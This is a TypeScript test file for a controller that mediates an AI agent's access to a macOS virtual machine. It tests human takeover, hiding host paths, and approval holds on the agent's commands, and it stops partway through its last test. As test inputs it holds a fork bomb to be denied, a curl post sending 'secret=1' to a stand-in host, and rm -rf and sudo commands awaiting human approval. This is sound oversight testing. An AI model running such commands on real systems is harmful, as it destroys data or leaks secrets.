import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Duplex } from 'node:stream';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import type {
  ApprovalTransaction,
  BatonPassBackend,
  BatonPassIpcRequest,
  FolderChangeWatchItem,
  SharedFolderGrant,
  VmLifecycleState,
} from '@batonpass/protocol';
import { BatonPassIpcClient, BatonPassIpcServer } from '@batonpass/core';
import {
  formatVmActionSubtitle,
  normalizeOverlayCoord,
  sanitizeFolderChangesForAgent,
  sanitizeOverlayText,
  toSanitizedSharedFolderViews,
  VmAgentController,
  type VmAgentOverlayPayload,
} from '../src/main/vm-agent-controller.js';
import { parseVmHostNdjsonLine, resolveVmBinaryPaths } from '../src/main/vm-studio-state.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const appRoot = path.resolve(__dirname, '..');

function makeTestHarness(opts?: {
  initialVmState?: VmLifecycleState;
  holdTimeoutMs?: number;
  callGuest?: (method: string, params: Record<string, unknown>, timeoutMs: number) => Promise<Record<string, unknown>>;
}) {
  let vmState: VmLifecycleState = opts?.initialVmState ?? 'stopped';
  const folders: SharedFolderGrant[] = [
    {
      id: 'grant-1',
      hostPath: '/Users/secret-host-user/Projects/demo-repo',
      mountName: 'demo-repo',
      mode: 'rw',
      enabled: true,
      addedAt: 1700000000000,
    },
    {
      id: 'grant-2',
      hostPath: '/Users/secret-host-user/Docs/disabled-dir',
      mountName: 'disabled-dir',
      mode: 'ro',
      enabled: false,
      addedAt: 1700000000001,
    },
  ];
  let folderChanges: FolderChangeWatchItem[] = [
    {
      grantId: 'grant-1',
      mountName: 'demo-repo',
      hostPath: '/Users/secret-host-user/Projects/demo-repo',
      changedCount: 3,
      added: 1,
      modified: 2,
      deleted: 0,
      skippedGit: true,
      updatedAt: Date.now(),
    },
  ];
  const guestCalls: Array<{ method: string; params: Record<string, unknown> }> = [];
  const holdsCreated: Array<{ tx: ApprovalTransaction; nonce: string }> = [];
  const holdsResolved: ApprovalTransaction[] = [];

  const defaultCallGuest = async (method: string, params: Record<string, unknown>) => {
    guestCalls.push({ method, params });
    if (method === 'guest.observe') {
      return {
        displaySize: { width: 1440, height: 900, scale: 2 },
        screenshot: {
          mimeType: 'image/jpeg',
          base64: 'ZmFrZS1qcGVn',
          displayWidth: 1440,
          displayHeight: 900,
          imageWidth: 1280,
          imageHeight: 800,
          scale: 2,
        },
        windows: [
          {
            windowId: 101,
            ownerName: 'Terminal',
            ownerPid: 500,
            title: 'zsh',
            bounds: { x: 10, y: 20, width: 800, height: 600 },
            isOnScreen: true,
            layer: 0,
          },
        ],
        apps: [
          { name: 'Terminal', bundleId: 'com.apple.Terminal', pid: 500, active: true, hidden: false },
          { name: 'Finder', bundleId: 'com.apple.finder', pid: 200, active: false, hidden: false },
        ],
        ax: {
          appName: 'Terminal',
          bundleId: 'com.apple.Terminal',
          nodes: [{ role: 'AXWindow', title: 'zsh', redacted: false }],
          truncated: false,
          redactedCount: 0,
        },
      };
    }
    if (method === 'guest.act') {
      return { ok: true };
    }
    if (method === 'guest.exec') {
      return {
        exitCode: 0,
        stdout: `executed:${String(params.command ?? '')}\n`,
        stderr: '',
        stdoutTruncated: false,
        stderrTruncated: false,
        timedOut: false,
        durationMs: 12,
      };
    }
    return { ok: true };
  };

  const controller = new VmAgentController({
    principalId: 'agent-main',
    holdTimeoutMs: opts?.holdTimeoutMs ?? 5_000,
    getVmState: () => vmState,
    getEnabledFolders: () => folders.filter((f) => f.enabled),
    getFolderChanges: () => folderChanges,
    callGuest: opts?.callGuest ?? defaultCallGuest,
    onHoldCreated: (tx, nonce) => {
      holdsCreated.push({ tx, nonce });
    },
    onHoldResolved: (tx) => {
      holdsResolved.push(tx);
    },
  });

  return {
    controller,
    guestCalls,
    holdsCreated,
    holdsResolved,
    setVmState: (s: VmLifecycleState) => {
      vmState = s;
    },
    setFolderChanges: (next: FolderChangeWatchItem[]) => {
      folderChanges = next;
    },
  };
}

test('VmAgentController enforces FloorArbiter privacy blinding, post-RPC takeover race abort, VmHumanDelta sanitization, and ack_delta gate (#181)', async () => {
  let observeGate: (() => void) | null = null;
  let postHandoffPhase = false;
  const guestCalls: string[] = [];

  const h = makeTestHarness({
    initialVmState: 'stopped',
    callGuest: async (method, params) => {
      guestCalls.push(method);
      if (method === 'guest.observe') {
        if (observeGate) {
          const release = observeGate;
          observeGate = null;
          await new Promise<void>((r) => {
            const orig = release;
            void orig;
            // Controlled externally via observeResolve
            observeResolve = r;
          });
        }
        return {
          displaySize: { width: 1440, height: 900, scale: 2 },
          screenshot: {
            mimeType: 'image/jpeg',
            base64: 'c2VjcmV0LWZyYW1l',
            displayWidth: 1440,
            displayHeight: 900,
            imageWidth: 1280,
            imageHeight: 800,
            scale: 2,
          },
          windows: [
            {
              windowId: 202,
              ownerName: postHandoffPhase ? 'Safari' : 'Terminal',
              ownerPid: postHandoffPhase ? 600 : 500,
              title: postHandoffPhase ? 'Docs' : 'zsh',
              bounds: { x: 0, y: 0, width: 1000, height: 700 },
              isOnScreen: true,
              layer: 0,
            },
          ],
          apps: postHandoffPhase
            ? [
                { name: 'Safari', bundleId: 'com.apple.Safari', pid: 600, active: true, hidden: false },
                { name: 'Terminal', bundleId: 'com.apple.Terminal', pid: 500, active: false, hidden: false },
              ]
            : [
                { name: 'Terminal', bundleId: 'com.apple.Terminal', pid: 500, active: true, hidden: false },
              ],
        };
      }
      return { ok: true, params };
    },
  });
  let observeResolve: (() => void) | null = null;

  // 1. Stopped / Paused initial state: status omits hostPath; observe/act rejected; wrong principal rejected
  const statusStopped = await h.controller.vmStatus('agent-main');
  assert.equal(statusStopped.state, 'stopped');
  assert.equal(statusStopped.floor.state, 'Paused');
  assert.equal(statusStopped.floor.canAgentObserve, false);
  assert.deepEqual(statusStopped.sharedFolders, [
    { mountName: 'demo-repo', guestPath: '/Volumes/My Shared Files/demo-repo', mode: 'rw' },
  ]);
  assert.ok(
    !JSON.stringify(statusStopped).includes('secret-host-user'),
    'vm.status MUST NEVER leak hostPath',
  );
  await assert.rejects(() => h.controller.vmStatus('agent-evil'), /FORBIDDEN_PRINCIPAL|does not own/i);
  await assert.rejects(() => h.controller.vmObserve('agent-main', { want: ['screenshot'] }), /blocked/i);

  // 2. VM boots + Guest Agent connects -> Agent state active, observe succeeds
  h.setVmState('running');
  h.controller.onVmStartedFresh();
  h.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
    displaySize: { width: 1440, height: 900, scale: 2 },
  });

  const obs1 = await h.controller.vmObserve('agent-main', { want: ['screenshot', 'apps'], maxWidth: 1280 });
  assert.equal(obs1.state, 'Agent');
  assert.equal(obs1.screenshot?.displayWidth, 1440);
  assert.equal(obs1.apps?.[0]?.name, 'Terminal');

  // 3. In-flight observe race: human clicks Takeover BEFORE guest.observe resolves -> frame MUST be discarded!
  observeGate = () => {};
  const inflightObserve = h.controller.vmObserve('agent-main', { want: ['screenshot'] });
  // Wait a tick so guest.observe is actively awaiting
  await new Promise((r) => setImmediate(r));
  const humanSnap = h.controller.beginHumanTakeover();
  assert.equal(humanSnap.state, 'Human');
  assert.equal(humanSnap.canAgentObserve, false);
  assert.equal(humanSnap.canAgentAct, false);
  observeResolve?.();
  await assert.rejects(
    () => inflightObserve,
    /aborted|OBSERVATION_BLOCKED|changed during capture/i,
    'In-flight screenshot captured across human takeover MUST be discarded',
  );

  // 4. While Human holds floor: privacy-blinded status, observe blocked, act/exec blocked
  const statusHuman = await h.controller.vmStatus('agent-main');
  assert.equal(statusHuman.floor.state, 'Human');
  assert.equal(statusHuman.activeApp, null, 'activeApp must be hidden during Human takeover');
  assert.equal(statusHuman.pendingDelta, null);
  await assert.rejects(() => h.controller.vmObserve('agent-main', { want: ['apps'] }), /blocked/i);

  const actDuringHuman = await h.controller.vmAct('agent-main', {
    epoch: humanSnap.epoch,
    idempotencyKey: 'act-human-1',
    action: { kind: 'click', x: 100, y: 100 },
  });
  assert.equal(actDuringHuman.ok, false);
  assert.equal(actDuringHuman.code, 'HUMAN_ACTIVE');

  // 5. Human clicks Handoff -> Reconciling with sanitized VmHumanDelta (ZERO hostPath / grantId!)
  postHandoffPhase = true;
  const { snapshot: recSnap, delta } = await h.controller.completeHumanHandoff();
  assert.equal(recSnap.state, 'Reconciling');
  assert.equal(recSnap.canAgentObserve, true);
  assert.equal(recSnap.canAgentAct, false);
  assert.equal(delta.beforeActiveApp, 'Terminal');
  assert.equal(delta.afterActiveApp, 'Safari');
  assert.ok(delta.changedApps?.includes('+Safari'));
  assert.equal(delta.totalFolderChangedCount, 3);
  assert.equal(delta.folderChanges?.[0]?.guestPath, '/Volumes/My Shared Files/demo-repo');
  const deltaJson = JSON.stringify(delta);
  assert.ok(!deltaJson.includes('secret-host-user'), 'VmHumanDelta MUST NEVER leak hostPath');
  assert.ok(!deltaJson.includes('grant-1'), 'VmHumanDelta MUST NEVER leak internal grantId');

  // Reconciling: observe allowed & returns pendingDelta, but act/exec blocked even with new epoch!
  const obsRec = await h.controller.vmObserve('agent-main', { want: ['apps'] });
  assert.equal(obsRec.state, 'Reconciling');
  assert.equal(obsRec.pendingDelta?.deltaVersion, delta.deltaVersion);

  const actBeforeAck = await h.controller.vmAct('agent-main', {
    epoch: recSnap.epoch,
    idempotencyKey: 'act-reconcile-1',
    action: { kind: 'click', x: 200, y: 200 },
  });
  assert.equal(actBeforeAck.ok, false);
  assert.equal(actBeforeAck.code, 'DELTA_UNACKED');

  // Wrong deltaVersion rejected
  const badAck = await h.controller.vmFloorAckDelta('agent-main', { deltaVersion: delta.deltaVersion + 99 });
  assert.equal(badAck.ok, false);
  assert.equal(badAck.code, 'DELTA_VERSION_MISMATCH');

  // Exact deltaVersion transitions Reconciling -> Agent and unlocks writes
  const goodAck = await h.controller.vmFloorAckDelta('agent-main', {
    deltaVersion: delta.deltaVersion,
    seatInstanceId: recSnap.seatInstanceId,
  });
  assert.equal(goodAck.ok, true);
  assert.equal(goodAck.floor.state, 'Agent');
  assert.equal(goodAck.floor.canAgentAct, true);

  const actAfterAck = await h.controller.vmAct('agent-main', {
    epoch: goodAck.floor.epoch,
    idempotencyKey: 'act-after-ack-1',
    action: { kind: 'open_app', app: 'Visual Studio Code' },
  });
  assert.equal(actAfterAck.ok, true);

  // 6. Surface switch while Human -> pauses fail-closed so Agent stays blinded
  h.controller.beginHumanTakeover();
  h.controller.pauseHumanOnSurfaceSwitch();
  assert.equal(h.controller.getFloorSnapshot().state, 'Paused');
  assert.equal(h.controller.getFloorSnapshot().canAgentObserve, false);
});

test('VmAgentController enforces vm.act idempotency, bounds, and guest error mapping (#181)', async () => {
  let failMode: string | null = null;
  let calls = 0;
  const h = makeTestHarness({
    initialVmState: 'running',
    callGuest: async (method) => {
      calls += 1;
      if (failMode) throw new Error(failMode);
      return { ok: true, method };
    },
  });
  h.controller.onVmStartedFresh();
  h.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
  });
  const ep = h.controller.getFloorSnapshot().epoch;

  // Idempotent replay caches result without re-calling guest
  const first = await h.controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'k-click-1',
    action: { kind: 'click', x: 50, y: 80 },
  });
  assert.equal(first.ok, true);
  assert.equal(first.replayedFromCache, undefined);
  assert.equal(calls, 1);

  const replay = await h.controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'k-click-1',
    action: { kind: 'click', x: 50, y: 80 },
  });
  assert.equal(replay.ok, true);
  assert.equal(replay.replayedFromCache, true);
  assert.equal(calls, 1, 'Idempotent replay must NOT re-dispatch guest.act');

  // Same key + different payload -> IDEMPOTENCY_CONFLICT
  const conflict = await h.controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'k-click-1',
    action: { kind: 'click', x: 99, y: 99 },
  });
  assert.equal(conflict.ok, false);
  assert.equal(conflict.code, 'IDEMPOTENCY_CONFLICT');

  // Spotlight Cmd+' ' spacebar hotkey must be accepted (aligned with InputDriver.swift #188)
  const spotlight = await h.controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'k-spotlight',
    action: { kind: 'hotkey', key: ' ', modifiers: ['command'] },
  });
  assert.equal(spotlight.ok, true);

  // wait > 10000ms -> INVALID_TARGET
  const badWait = await h.controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'k-wait-too-long',
    action: { kind: 'wait', ms: 15_000 },
  });
  assert.equal(badWait.ok, false);
  assert.equal(badWait.code, 'INVALID_TARGET');

  // Guest permission error mapping
  failMode = 'ACCESSIBILITY_DENIED: grant accessibility';
  const permErr = await h.controller.vmAct('agent-main', {
    epoch: ep,
    idempotencyKey: 'k-perm-err',
    action: { kind: 'type', text: 'hello' },
  });
  assert.equal(permErr.ok, false);
  assert.equal(permErr.code, 'ACCESSIBILITY_DENIED');

  failMode = 'SCREEN_RECORDING_DENIED: grant screen recording';
  await assert.rejects(
    () => h.controller.vmObserve('agent-main', { want: ['screenshot'] }),
    (err: unknown) => (err as { errorCode?: string }).errorCode === 'SCREEN_RECORDING_DENIED',
  );
});

test('VmAgentController enforces vm.exec ALLOW / DENY / HOLD Commit Card approval, rejection, takeover cancellation, and timeout (#181)', async () => {
  const h = makeTestHarness({
    initialVmState: 'running',
    holdTimeoutMs: 5_000,
    callGuest: async (method, params) => {
      h.guestCalls.push({ method, params });
      if (params.command === 'python3 -c "print(\'A\'*70000)"') {
        return {
          exitCode: 0,
          stdout: 'A'.repeat(70_000),
          stderr: '',
          stdoutTruncated: false,
          stderrTruncated: false,
          timedOut: false,
          durationMs: 10,
        };
      }
      return {
        exitCode: 0,
        stdout: `ok:${String(params.command)}`,
        stderr: '',
        stdoutTruncated: false,
        stderrTruncated: false,
        timedOut: false,
        durationMs: 8,
      };
    },
  });
  h.controller.onVmStartedFresh();
  h.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
  });
  const ep = h.controller.getFloorSnapshot().epoch;

  // 1. ALLOW safe command + defensive 64 KiB stdout truncation + idempotent replay
  const allowRes = await h.controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'exec-allow-1',
    command: 'ls -la',
  });
  assert.equal(allowRes.ok, true);
  assert.equal(allowRes.decision, 'ALLOW');
  assert.equal(allowRes.exitCode, 0);
  assert.equal(allowRes.stdout, 'ok:ls -la');
  assert.equal(h.guestCalls.length, 1);

  const allowReplay = await h.controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'exec-allow-1',
    command: 'ls -la',
  });
  assert.equal(allowReplay.ok, true);
  assert.equal(allowReplay.replayedFromCache, true);
  assert.equal(h.guestCalls.length, 1);

  const bigOut = await h.controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'exec-big-1',
    command: 'python3 -c "print(\'A\'*70000)"',
  });
  assert.equal(bigOut.ok, true);
  assert.equal(bigOut.stdoutTruncated, true);
  assert.equal(Buffer.byteLength(bigOut.stdout ?? '', 'utf8'), 64 * 1024);

  // 2. DENY destructive command -> NEVER invokes guest
  const callsBeforeDeny = h.guestCalls.length;
  const denyRes = await h.controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'exec-deny-1',
    command: ':(){ :|:& };:',
  });
  assert.equal(denyRes.ok, false);
  assert.equal(denyRes.decision, 'DENY');
  assert.equal(denyRes.code, 'COMMAND_DENIED');
  assert.equal(h.guestCalls.length, callsBeforeDeny);

  // 3. HOLD risky command (`sudo`) -> Commit Card created -> wrong nonce/fields rejected -> valid approve executes!
  const holdPromise = h.controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'exec-hold-approve',
    command: 'sudo ls /var/root',
    cwd: '/tmp',
  });
  assert.equal(h.holdsCreated.length, 1);
  assert.equal(h.controller.hasActiveHold(), true);
  const { tx: holdTx, nonce: holdNonce } = h.holdsCreated[0]!;
  assert.equal(holdTx.target.method, 'EXEC');
  assert.equal(holdTx.target.operationId, 'vm.exec');
  assert.equal(holdTx.businessFields.command, 'sudo ls /var/root');
  assert.equal(holdTx.businessFields.cwd, '/tmp');
  assert.equal(h.controller.listOutbox('agent-main').length, 1);

  // Tampered nonce must fail
  const badNonce = h.controller.approvalManager.resolveDecision({
    txId: holdTx.txId,
    decision: 'approve',
    expectedBusinessFields: holdTx.businessFields,
    expectedPolicyVersion: holdTx.policyVersion,
    trustedUiNonce: 'forged-nonce',
  });
  assert.equal(badNonce.ok, false);
  assert.equal(badNonce.code, 'INVALID_NONCE');

  // Tampered command field must fail
  const badFields = h.controller.approvalManager.resolveDecision({
    txId: holdTx.txId,
    decision: 'approve',
    expectedBusinessFields: { ...holdTx.businessFields, command: 'ls /tmp' },
    expectedPolicyVersion: holdTx.policyVersion,
    trustedUiNonce: holdNonce,
  });
  assert.equal(badFields.ok, false);
  assert.equal(badFields.code, 'FIELDS_MISMATCH');

  // Exact human approval releases execution
  const approved = h.controller.approvalManager.resolveDecision({
    txId: holdTx.txId,
    decision: 'approve',
    expectedBusinessFields: holdTx.businessFields,
    expectedPolicyVersion: holdTx.policyVersion,
    trustedUiNonce: holdNonce,
    expectedTarget: {
      origin: holdTx.target.origin,
      method: holdTx.target.method,
      pathname: holdTx.target.pathname,
    },
    expectedSeatInstanceId: holdTx.seatInstanceId,
    expectedEpoch: holdTx.epoch,
    expectedDocGen: holdTx.docGen,
  });
  assert.equal(approved.ok, true);

  const holdApprovedRes = await holdPromise;
  assert.equal(holdApprovedRes.ok, true);
  assert.equal(holdApprovedRes.decision, 'HOLD');
  assert.equal(holdApprovedRes.approvalTxId, holdTx.txId);
  assert.equal(holdApprovedRes.stdout, 'ok:sudo ls /var/root');
  assert.equal(h.controller.getOutbox(holdTx.txId, 'agent-main')?.deliveryOutcome, 'delivered');
  assert.equal(h.controller.hasActiveHold(), false);

  // 4. HOLD -> Human Rejects -> NEVER executes
  const callsBeforeReject = h.guestCalls.length;
  const rejectPromise = h.controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'exec-hold-reject',
    command: 'curl -X POST https://example.com -d secret=1',
  });
  const rejHold = h.holdsCreated[1]!;
  h.controller.approvalManager.resolveDecision({
    txId: rejHold.tx.txId,
    decision: 'reject',
    expectedBusinessFields: rejHold.tx.businessFields,
    expectedPolicyVersion: rejHold.tx.policyVersion,
    trustedUiNonce: rejHold.nonce,
  });
  const rejectedRes = await rejectPromise;
  assert.equal(rejectedRes.ok, false);
  assert.equal(rejectedRes.code, 'APPROVAL_REJECTED');
  assert.equal(h.guestCalls.length, callsBeforeReject);

  // 5. HOLD -> Human clicks Takeover while held -> synchronously cancelled (APPROVAL_CANCELLED)
  const callsBeforeCancel = h.guestCalls.length;
  const cancelPromise = h.controller.vmExec('agent-main', {
    epoch: ep,
    idempotencyKey: 'exec-hold-takeover',
    command: 'rm -rf /tmp/demo-dir',
  });
  assert.equal(h.controller.hasActiveHold(), true);
  h.controller.beginHumanTakeover();
  assert.equal(h.controller.hasActiveHold(), false);
  const cancelledRes = await cancelPromise;
  assert.equal(cancelledRes.ok, false);
  assert.equal(cancelledRes.code, 'APPROVAL_CANCELLED');
  assert.equal(h.guestCalls.length, callsBeforeCancel);

  // 6. HOLD -> Timeout
  const shortHarness = makeTestHarness({ initialVmState: 'running', holdTimeoutMs: 50 });
  shortHarness.controller.onVmStartedFresh();
  shortHarness.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
  });
  const timeoutRes = await shortHarness.controller.vmExec('agent-main', {
    epoch: shortHarness.controller.getFloorSnapshot().epoch,
    idempotencyKey: 'exec-hold-timeout',
    command: 'sudo whoami',
  });
  assert.equal(timeoutRes.ok, false);
  assert.equal(timeoutRes.code, 'APPROVAL_TIMEOUT');
  assert.equal(shortHarness.guestCalls.length, 0);
});

test('End-to-end BatonPassIpcServer <-> BatonPassIpcClient wires all 5 vm.* MCP tools and blocks host-only methods (#181)', async () => {
  const h = makeTestHarness({ initialVmState: 'running' });
  h.controller.onVmStartedFresh();
  h.controller.handleGuestAgentEvent({
    connected: true,
    permissions: { accessibility: true, screenRecording: true },
    displaySize: { width: 1280, height: 800, scale: 2 },
  });

  const backend: BatonPassBackend = {
    seatList: async () => ({ seats: [] }),
    seatOpen: async () => { throw new Error('unused'); },
    seatClose: async () => { throw new Error('unused'); },
    observe: async () => { throw new Error('unused'); },
    act: async () => { throw new Error('unused'); },
    floorStatus: async () => { throw new Error('unused'); },
    floorWait: async () => { throw new Error('unused'); },
    floorAckDelta: async () => { throw new Error('unused'); },
    outboxList: async (principalId) => ({ transactions: h.controller.listOutbox(principalId) }),
    outboxGet: async (principalId, p) => ({ transaction: h.controller.getOutbox(p.txId, principalId) }),
    vmStatus: (p) => h.controller.vmStatus(p),
    vmObserve: (p, params) => h.controller.vmObserve(p, params),
    vmAct: (p, params) => h.controller.vmAct(p, params),
    vmExec: (p, params) => h.controller.vmExec(p, params),
    vmFloorAckDelta: (p, params) => h.controller.vmFloorAckDelta(p, params),
  };

  const server = new BatonPassIpcServer({
    socketPath: path.join(os.tmpdir(), 'unused-in-memory-vm-ipc.sock'),
    backend,
  });
  const token = server.issuePrincipalToken('agent-main');

  // Wire BatonPassIpcClient directly to BatonPassIpcServer.processRequest via in-memory Duplex stream
  // (exercises full JSON-RPC 2.0 framing, bearer auth, Zod schema checks & allowlist cleanly in sandboxed CI).
  const createInMemoryConnection = (): Duplex => {
    let lineBuf = '';
    const stream = new Duplex({
      read() {},
      write(chunk, _enc, cb) {
        lineBuf += Buffer.from(chunk).toString('utf8');
        const nl = lineBuf.indexOf('\n');
        if (nl !== -1) {
          const raw = lineBuf.slice(0, nl).trim();
          lineBuf = lineBuf.slice(nl + 1);
          const req = JSON.parse(raw) as BatonPassIpcRequest;
          void server.processRequest(req).then((resp) => {
            stream.push(JSON.stringify(resp) + '\n');
            stream.push(null);
          });
        }
        cb();
      },
    });
    queueMicrotask(() => stream.emit('connect'));
    return stream;
  };
  const client = new BatonPassIpcClient({
    socketPath: '/in-memory/vm-ipc.sock',
    token,
    createConnection: createInMemoryConnection,
  });

  const status = (await client.call('vm.status', {})) as {
    guestConnected: boolean;
    floor: { epoch: number; state: string };
    sharedFolders: Array<{ mountName: string; guestPath: string }>;
  };
  assert.equal(status.guestConnected, true);
  assert.equal(status.floor.state, 'Agent');
  assert.equal(status.sharedFolders[0]?.guestPath, '/Volumes/My Shared Files/demo-repo');
  assert.ok(!JSON.stringify(status).includes('secret-host-user'));

  const obs = (await client.call('vm.observe', { want: ['screenshot', 'apps'], maxWidth: 1024 })) as {
    screenshot?: { displayWidth: number };
  };
  assert.equal(obs.screenshot?.displayWidth, 1440);

  const act = (await client.call('vm.act', {
    epoch: status.floor.epoch,
    idempotencyKey: 'ipc-act-1',
    action: { kind: 'click', x: 10, y: 20 },
  })) as { ok: boolean };
  assert.equal(act.ok, true);

  const execRes = (await client.call('vm.exec', {
    epoch: status.floor.epoch,
    idempotencyKey: 'ipc-exec-1',
    command: 'pwd',
  })) as { ok: boolean; stdout?: string };
  assert.equal(execRes.ok, true);
  assert.equal(execRes.stdout, 'executed:pwd\n');

  // Verify vm.floor.ack_delta end-to-end via MCP IPC after human handoff
  h.controller.beginHumanTakeover();
  const { delta } = await h.controller.completeHumanHandoff();
  const ackRes = (await client.call('vm.floor.ack_delta', {
    deltaVersion: delta.deltaVersion,
  })) as { ok: boolean; floor: { state: string } };
  assert.equal(ackRes.ok, true);
  assert.equal(ackRes.floor.state, 'Agent');

  // Host-only / dangerous methods MUST be rejected by MCP IPC server
  for (const forbidden of [
    'approve',
    'vm.send_clipboard',
    'vm.set_folders',
    'vm.expand_disk',
    'vm.install',
    'clipboard.read',
  ]) {
    await assert.rejects(
      () => client.call(forbidden, {}),
      (err: unknown) => (err as { errorCode?: string }).errorCode === 'METHOD_NOT_ALLOWED',
    );
  }
});

test('Guest Agent NDJSON parser, tools-dir resolver, Commit Card host, UI badges, and zero host/clipboard MCP exposure (#181)', () => {
  // 1. guest_agent NDJSON parsing
  const ga = parseVmHostNdjsonLine(
    JSON.stringify({
      event: 'guest_agent',
      connected: true,
      permissions: { accessibility: true, screenRecording: false },
      displaySize: { width: 1440, height: 900, scale: 2 },
    }),
  );
  assert.deepEqual(ga, {
    event: 'guest_agent',
    connected: true,
    permissions: { accessibility: true, screenRecording: false },
    displaySize: { width: 1440, height: 900, scale: 2 },
  });

  const bins = resolveVmBinaryPaths({ moduleDir: path.join(appRoot, 'src', 'main') });
  assert.match(bins.guestToolsDir, /packages\/macos-vm\/bin\/guest-tools$/);

  assert.equal(formatVmActionSubtitle({ kind: 'open_app', app: 'Visual Studio Code' }), '打开 Visual Studio Code');
  assert.deepEqual(
    toSanitizedSharedFolderViews([
      { id: '1', hostPath: '/Users/x/work', mountName: 'work', mode: 'ro', enabled: true, addedAt: 1 },
    ]),
    [{ mountName: 'work', guestPath: '/Volumes/My Shared Files/work', mode: 'ro' }],
  );
  const san = sanitizeFolderChangesForAgent([
    {
      grantId: 'g1',
      mountName: 'work',
      hostPath: '/Users/x/work',
      changedCount: 2,
      added: 1,
      modified: 1,
      deleted: 0,
      skippedGit: true,
      updatedAt: 100,
    },
  ]);
  assert.equal(san[0]?.guestPath, '/Volumes/My Shared Files/work');
  assert.equal('hostPath' in (san[0] as Record<string, unknown>), false);
  assert.equal('grantId' in (san[0] as Record<string, unknown>), false);

  // 2. VmCommitCardHost security invariants
  const commitHostSrc = fs.readFileSync(path.join(appRoot, 'src', 'main', 'vm-commit-card.ts'), 'utf8');
  assert.match(commitHostSrc, /setAlwaysOnTop\(true,\s*'modal-panel'\)/);
  assert.match(commitHostSrc, /commit-card-preload\.cjs/);
  assert.match(commitHostSrc, /commit-card\.html/);
  assert.match(commitHostSrc, /tx\.seatId !== VM_MACOS_SEAT_ID/);
  assert.match(commitHostSrc, /this\.approvalManager\.cancel\(txId,\s*'human_rejected'\)/);

  // 3. Glass & VM Studio UI badges, human-only clipboard button, 2-step guide, zero innerHTML
  const glassHtml = fs.readFileSync(path.join(appRoot, 'src', 'ui', 'glass.html'), 'utf8');
  const glassJs = fs.readFileSync(path.join(appRoot, 'src', 'ui', 'glass.js'), 'utf8');
  const studioHtml = fs.readFileSync(path.join(appRoot, 'src', 'ui', 'vm-studio.html'), 'utf8');
  const studioJs = fs.readFileSync(path.join(appRoot, 'src', 'ui', 'vm-studio.js'), 'utf8');
  const commitJs = fs.readFileSync(path.join(appRoot, 'src', 'ui', 'commit-card.js'), 'utf8');

  assert.match(glassHtml, /id="btn-macos-guest-agent"/);
  assert.match(glassHtml, /id="btn-macos-clipboard"/);
  assert.match(glassJs, /🟢 MCP 就绪/);
  assert.match(glassJs, /⚪ 安装 Guest Agent/);
  assert.match(glassJs, /vm\.agentActionText/);
  assert.ok(!/innerHTML/i.test(glassJs));

  assert.match(studioHtml, /id="vm-guest-agent-box"/);
  assert.match(studioHtml, /id="btn-studio-send-clipboard"/);
  assert.match(studioHtml, /Install BatonPass Agent\.command/);
  assert.match(studioJs, /sendClipboardToGuest/);
  assert.ok(!/innerHTML/i.test(studioJs));

  assert.match(commitJs, /operationId === 'vm\.exec'/);
  assert.match(commitJs, /批准执行/);
  assert.ok(!/innerHTML/i.test(commitJs));

  // 4. SeatManager exposes ONLY the 5 formal VM MCP methods via narrow VmAgentBridge (ZERO host/clipboard/grant/install methods!)
  const seatMgrSrc = fs.readFileSync(path.join(appRoot, 'src', 'main', 'seat-manager.ts'), 'utf8');
  assert.match(seatMgrSrc, /interface VmAgentBridge/);
  assert.ok(
    !/sendClipboardToGuest|clipboard\.readText|FolderGrantStore|ApfsFolderTimeMachine|VmManager|vm\.set_folders|vm\.expand_disk|vm\.relocate_recovery|guest\.set_clipboard/.test(
      seatMgrSrc,
    ),
    'SeatManager must NEVER expose clipboard or host-admin VM APIs',
  );

  // 5. #191 / #192 regression invariants in vm-manager.ts & vm-commit-card.ts
  const vmMgrSrc = fs.readFileSync(path.join(appRoot, 'src', 'main', 'vm-manager.ts'), 'utf8');
  assert.match(vmMgrSrc, /ev\.state === 'running' && prevState === 'paused'/);
  assert.match(vmMgrSrc, /if \(this\.vmHumanTakeover\) \{[\s\S]*?beginHumanTakeover\(\)/);
  assert.match(commitHostSrc, /tx\.terminalReason === 'human_rejected'/);
});

test('VmAgentController regression checks: superseded handoff abort, cross-boot idempotency reset, sensitive window redaction & VsockBridge error mapping (#192)', async () => {
  let handoffResolve: (() => void) | null = null;
  let guestErr: string | null = null;
  let execCalls = 0;

  const h = makeTestHarness({
    initialVmState: 'running',
    callGuest: async (method) => {
      if (guestErr) throw new Error(guestErr);
      if (method === 'guest.observe' && handoffResolve === null) {
        return {
          windows: [
            {
              windowId: 1,
              ownerName: 'Passwords',
              ownerPid: 700,
              title: 'SuperSecretBankLogin',
              bounds: { x: 0, y: 0, width: 600, height: 400 },
              isOnScreen: true,
              layer: 0,
            },
            {
              windowId: 2,
              ownerName: 'Keychain Access',
              ownerPid: 701,
              title: 'login.keychain-db',
              bounds: { x: 0, y: 0, width: 600, height: 400 },
              isOnScreen: true,
              layer: 0,
            },
            {
              windowId: 3,
              ownerName: 'Terminal',
              ownerPid: 500,
              title: 'zsh',
              bounds: { x: 0, y: 0, width: 600, height: 400 },
              isOnScreen: true,
              layer: 0,
            },
          ],
          apps: [{ name: 'Terminal', pid: 500, active: true, hidden: false }],
        };
      }
      if (method === 'guest.observe') {
        await new Promise<void>((r) => {
          handoffResolve = r;
        });
        return { apps: [], windows: [] };
      }
      if (method === 'guest.exec') {
        execCalls += 1;
        return { exitCode: 0, stdout: `run-${execCalls}`, stderr: '', timedOut: false, durationMs: 5 };
      }
      return { ok: true };
    },
  });

